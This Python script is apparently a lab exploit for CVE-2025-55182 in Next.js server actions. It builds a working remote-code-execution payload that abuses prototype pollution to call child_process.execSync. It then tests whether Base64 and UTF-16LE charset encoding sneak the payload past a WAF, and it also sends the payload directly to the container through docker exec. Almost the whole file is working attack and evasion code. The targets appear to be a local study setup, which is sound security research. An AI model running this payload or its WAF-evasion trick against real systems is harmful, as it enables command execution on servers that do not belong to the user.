#!/usr/bin/env python3
"""
Base64 encoding investigation — CVE-2025-55182

Tests whether Base64-encoded payloads achieve RCE when the WAF is bypassed.
Busboy has EXPLICIT base64 support (Buffer.base64Slice).

Test 1: Send through WAF (expect 403, then check which rules caught it)
Test 2: Send directly to Next.js via docker exec curl (bypassing WAF entirely)
Test 3: Compare raw bytes of base64 payload to see what WAF pattern-matches

Usage:
  python3 test_base64.py [host] [cmd]
  python3 test_base64.py https://localhost id
"""

import sys, json, uuid, re, warnings, codecs, base64, subprocess
import requests

warnings.filterwarnings("ignore")

TARGET = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "https://localhost"
CMD    = sys.argv[2] if len(sys.argv) > 2 else "id"

GREEN  = "\033[92m"
RED    = "\033[91m"
YELLOW = "\033[93m"
BLUE   = "\033[94m"
CYAN   = "\033[96m"
DIM    = "\033[2m"
BOLD   = "\033[1m"
RESET  = "\033[0m"


# ── Payload ──────────────────────────────────────────────────────────────────

def _flight_fields(cmd):
    safe = cmd.replace("\\", "\\\\").replace("'", "\\'")
    prefix = (
        f"var res=process.mainModule.require('child_process')"
        f".execSync('{safe}',{{timeout:5000}}).toString().trim();"
        f"throw Object.assign(new Error('NEXT_REDIRECT'),{{digest:`${{res}}`}});"
    )
    field_0 = json.dumps({
        "then":   "$1:__proto__:then",
        "status": "resolved_model",
        "reason": -1,
        "value":  '{"then": "$B0"}',
        "_response": {
            "_prefix":   prefix,
            "_formData": {"get": "$1:constructor:constructor"},
        },
    })
    return {"0": field_0, "1": '"$@0"'}


def _build_body(fields, charset_name, encode_fn):
    boundary = uuid.uuid4().hex
    parts = b""
    for name, value in fields.items():
        parts += (
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="{name}"\r\n'
            f"Content-Type: text/plain; charset={charset_name}\r\n\r\n"
        ).encode("ascii")
        parts += encode_fn(value)
        parts += b"\r\n"
    parts += f"--{boundary}--\r\n".encode("ascii")
    return parts, boundary


def _parse_digest(text):
    m = re.search(r'"digest"\s*:\s*"([^"]*)"', text)
    return m.group(1) if m else None


def encode_base64(s):
    return base64.b64encode(s.encode("utf-8"))


def encode_utf8(s):
    return s.encode("utf-8")


def encode_utf16le(s):
    return s.encode("utf-16-le")


# ── Tests ────────────────────────────────────────────────────────────────────

print(f"\n{BOLD}{BLUE}Base64 Encoding Investigation — CVE-2025-55182{RESET}")
print(f"Target  : {TARGET}")
print(f"Command : {CMD!r}\n")

fields = _flight_fields(CMD)

# ── Show what Base64 payload looks like ──────────────────────────────────
print(f"{BOLD}{'─' * 70}{RESET}")
print(f"{BOLD}Payload Analysis{RESET}\n")

for key, value in fields.items():
    utf8_bytes = value.encode("utf-8")
    b64_bytes = base64.b64encode(utf8_bytes)

    print(f"  Field '{key}' ({len(value)} chars):")
    print(f"    UTF-8 size:  {len(utf8_bytes)} bytes")
    print(f"    Base64 size: {len(b64_bytes)} bytes")
    print(f"    Base64 text: {DIM}{b64_bytes[:120].decode()}...{RESET}")
    print()

# Check if any dangerous patterns survive in base64 output
dangerous_patterns = [
    "__proto__", "constructor", "process", "require",
    "child_process", "execSync", "exec", "spawn",
    "mainModule", "throw", "Error",
]
b64_field0 = base64.b64encode(fields["0"].encode("utf-8")).decode()
print(f"  {BOLD}Pattern survival check in Base64 of field 0:{RESET}")
found_patterns = []
for pat in dangerous_patterns:
    if pat.lower() in b64_field0.lower():
        found_patterns.append(pat)
        print(f"    {RED}FOUND{RESET}: '{pat}' appears in base64 output!")
    else:
        print(f"    {GREEN}SAFE{RESET}:  '{pat}' not found in base64 output")

print()

# ── Test 1: Through WAF ─────────────────────────────────────────────────
print(f"{BOLD}{'─' * 70}{RESET}")
print(f"{BOLD}Test 1: Base64 through WAF{RESET}\n")

body, boundary = _build_body(fields, "Base64", encode_base64)
try:
    r = requests.post(
        f"{TARGET}/",
        data=body,
        headers={
            "Next-Action": "x",
            "Content-Type": f"multipart/form-data; boundary={boundary}",
        },
        verify=False,
        timeout=10,
    )
    print(f"  Status: {r.status_code}")
    if r.status_code == 403:
        print(f"  {RED}WAF BLOCKED{RESET}")
        print(f"  Response body (first 300 chars):")
        print(f"  {DIM}{r.text[:300]}{RESET}")
    elif r.status_code == 500:
        digest = _parse_digest(r.text)
        if digest:
            print(f"  {GREEN}RCE via Base64!{RESET} Digest: {CYAN}{digest}{RESET}")
        else:
            print(f"  {YELLOW}500 error, no digest{RESET}")
            print(f"  {DIM}{r.text[:300]}{RESET}")
    else:
        print(f"  {DIM}{r.text[:300]}{RESET}")
except Exception as e:
    print(f"  {RED}Error: {e}{RESET}")

print()

# ── Test 2: Through WAF with UTF-16LE (control) ────────────────────────
print(f"{BOLD}{'─' * 70}{RESET}")
print(f"{BOLD}Test 2: UTF-16LE through WAF (control){RESET}\n")

body2, boundary2 = _build_body(fields, "UTF-16LE", encode_utf16le)
try:
    r2 = requests.post(
        f"{TARGET}/",
        data=body2,
        headers={
            "Next-Action": "x",
            "Content-Type": f"multipart/form-data; boundary={boundary2}",
        },
        verify=False,
        timeout=10,
    )
    print(f"  Status: {r2.status_code}")
    if r2.status_code == 500:
        digest = _parse_digest(r2.text)
        if digest:
            print(f"  {GREEN}RCE confirmed{RESET}: {CYAN}{digest}{RESET}")
        else:
            print(f"  {YELLOW}500 no digest{RESET}")
    else:
        print(f"  {DIM}{r2.text[:200]}{RESET}")
except Exception as e:
    print(f"  {RED}Error: {e}{RESET}")

print()

# ── Test 3: Base64 directly to Next.js (bypass WAF) ────────────────────
print(f"{BOLD}{'─' * 70}{RESET}")
print(f"{BOLD}Test 3: Base64 directly to Next.js (bypassing WAF via docker exec){RESET}\n")

# Build the multipart body for direct send
body3, boundary3 = _build_body(fields, "Base64", encode_base64)

# Save body to temp file and use docker exec + curl
import tempfile, os
tmpfile = "/tmp/base64_payload.bin"
with open(tmpfile, "wb") as f:
    f.write(body3)

# Use docker exec to curl directly to Next.js on port 3000
docker_cmd = (
    f"docker exec -i vulnerability-chain-study-nextjs-1 "
    f"sh -c 'cat > /tmp/payload.bin && "
    f"wget -q -O- --post-file=/tmp/payload.bin "
    f"--header=\"Next-Action: x\" "
    f"--header=\"Content-Type: multipart/form-data; boundary={boundary3}\" "
    f"http://localhost:3000/ 2>&1 || true'"
)

print(f"  Sending via: docker exec → wget → localhost:3000")
print(f"  Boundary: {boundary3}")
print()

try:
    # Pipe the body into docker exec
    result = subprocess.run(
        docker_cmd,
        shell=True,
        input=body3,
        capture_output=True,
        timeout=15,
    )
    stdout = result.stdout.decode("utf-8", errors="replace")
    stderr = result.stderr.decode("utf-8", errors="replace")
    print(f"  Exit code: {result.returncode}")
    if stdout:
        print(f"  Response:")
        print(f"  {DIM}{stdout[:500]}{RESET}")
        digest = _parse_digest(stdout)
        if digest:
            print(f"\n  {GREEN}{BOLD}BASE64 RCE CONFIRMED!{RESET} Digest: {CYAN}{digest}{RESET}")
        else:
            print(f"\n  {YELLOW}No digest found in response{RESET}")
    if stderr:
        print(f"  Stderr: {DIM}{stderr[:300]}{RESET}")
except Exception as e:
    print(f"  {RED}Error: {e}{RESET}")

print()

# ── Test 4: UTF-8 directly to Next.js (control — no WAF) ───────────────
print(f"{BOLD}{'─' * 70}{RESET}")
print(f"{BOLD}Test 4: UTF-8 directly to Next.js (control — proves direct path works){RESET}\n")

body4, boundary4 = _build_body(fields, "UTF-8", encode_utf8)

docker_cmd2 = (
    f"docker exec -i vulnerability-chain-study-nextjs-1 "
    f"sh -c 'cat > /tmp/payload.bin && "
    f"wget -q -O- --post-file=/tmp/payload.bin "
    f"--header=\"Next-Action: x\" "
    f"--header=\"Content-Type: multipart/form-data; boundary={boundary4}\" "
    f"http://localhost:3000/ 2>&1 || true'"
)

print(f"  Sending UTF-8 payload via: docker exec → wget → localhost:3000")
print()

try:
    result2 = subprocess.run(
        docker_cmd2,
        shell=True,
        input=body4,
        capture_output=True,
        timeout=15,
    )
    stdout2 = result2.stdout.decode("utf-8", errors="replace")
    if stdout2:
        print(f"  Response:")
        print(f"  {DIM}{stdout2[:500]}{RESET}")
        digest2 = _parse_digest(stdout2)
        if digest2:
            print(f"\n  {GREEN}UTF-8 RCE confirmed (direct){RESET}: {CYAN}{digest2}{RESET}")
        else:
            print(f"\n  {YELLOW}No digest{RESET}")
except Exception as e:
    print(f"  {RED}Error: {e}{RESET}")

print()
print(f"{BOLD}{'=' * 70}{RESET}")
print(f"{BOLD}Conclusion{RESET}")
print(f"  If Test 3 shows RCE: Base64 bypass works at the app layer.")
print(f"  The WAF block (Test 1) means CRS catches base64 payloads,")
print(f"  but AWS WAF (without CRS rules) might not.\n")
